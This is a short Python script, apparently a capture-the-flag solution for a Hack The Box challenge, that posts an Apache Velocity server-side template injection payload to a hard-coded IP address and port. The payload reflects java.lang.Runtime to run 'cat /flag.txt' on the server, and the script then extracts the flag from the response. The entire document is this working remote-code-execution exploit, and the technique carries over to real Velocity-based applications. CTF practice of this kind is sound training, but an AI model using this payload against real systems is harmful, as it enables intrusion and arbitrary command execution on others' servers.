#!/usr/bin/python3
import re
import requests

url = f"http://154.57.164.65:30506/"

# Lệnh bạn muốn thực thi
command = "cat /flag*"

payload = """
#set($x='')
#set($rt=$x.class.forName('java.lang.Runtime'))
#set($ex=$rt.getRuntime().exec('cat /flag.txt'))
#set($in=$ex.getInputStream())
#set($is=$x.class.forName('java.io.InputStream'))
#set($scanner=$x.class.forName('java.util.Scanner').getConstructor($is).newInstance($in).useDelimiter('\\A'))
#if($scanner.hasNext())$scanner.next()#end
"""

try:
    print("[-] Sending payload...")
    req = requests.post(url, params={'text': payload}, timeout=15)
    
    print("\n[+] Response:")
    print(req.text.strip())
    
    flag_match = re.search(r'HTB\{[^}]*\}', req.text)
    if flag_match:
        print(f"[+] Flag: {flag_match.group(0)}")
    else:
        print("[-] No flag found in response.")

except requests.exceptions.RequestException as e:
    print(f"\n[!] An error occurred: {e}")